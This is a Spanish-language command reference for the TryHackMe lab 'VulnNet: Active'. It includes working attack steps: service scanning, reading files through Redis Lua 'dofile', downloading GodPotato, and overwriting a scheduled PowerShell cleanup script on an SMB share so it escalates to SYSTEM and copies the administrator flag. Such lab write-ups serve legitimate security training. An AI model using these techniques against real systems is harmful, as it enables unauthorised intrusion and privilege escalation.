# Comandos de referencia — LAB-027: VulnNet: Active

Los comandos se transcriben para documentar la ruta. Sustituye la IP por la que TryHackMe asigne en cada sesión. La contraseña se deja como marcador.

## Reconocimiento dirigido

```bash
nmap -Pn -sV -p 53,135,139,445,464,6379,9389 10.66.130.10
```

**Qué hace:** consulta solo puertos relevantes y obtiene una huella básica de los servicios. En la sesión devolvió Redis 2.8.2402 en 6379, SMB en 445 y servicios Windows/AD en los otros puertos.

## Comprobar Redis y leer user.txt

```bash
redis-cli -h 10.66.130.10 PING
redis-cli -h 10.66.130.10 INFO keyspace
redis-cli -h 10.66.130.10 EVAL 'return dofile([[C:\Users\enterprise-security\Desktop\user.txt]])' 0
```

`PING` devolvió `PONG`. `INFO keyspace` no mostró claves. `dofile` interpretó el texto como Lua y produjo un error de análisis que permitió recuperar el valor de la flag.

## SMB

```bash
smbclient -L //10.67.147.147 -N
smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -m SMB3 -c 'ls'
```

La sesión anónima no listó recursos utilizables; con la cuenta válida se listó el script de limpieza.

## Subir GodPotato y el script preparado

```bash
wget -q https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe -O /tmp/GodPotato-NET4.exe
timeout 15s smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -m SMB3 -c 'put /tmp/GodPotato-NET4.exe GodPotato-NET4.exe'
```

Script PowerShell usado como payload:

```powershell
$exe = 'C:\Enterprise-Share\GodPotato-NET4.exe'
$out = 'C:\Enterprise-Share\system.txt'
& $exe -cmd "cmd /c type C:\Users\Administrator\Desktop\system.txt > $out"
```

Después se sustituyó el archivo en la carpeta compartida:

```bash
timeout 15s smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -m SMB3 -c 'put /tmp/PurgeIrrelevantData_1826.ps1 PurgeIrrelevantData_1826.ps1'
```

Recuperación tras la ejecución programada:

```bash
timeout 15s smbclient //10.67.147.147/Enterprise-Share -W VULNNET -U 'enterprise-security%<CLAVE_LAB>' -m SMB3 -c 'get system.txt /tmp/system.txt' && cat /tmp/system.txt
```

La primera consulta de `system.txt` devolvió `NT_STATUS_OBJECT_NAME_NOT_FOUND`; el alumno confirmó más tarde que completó la máquina. No se transcribe un valor que no aparece en la conversación.
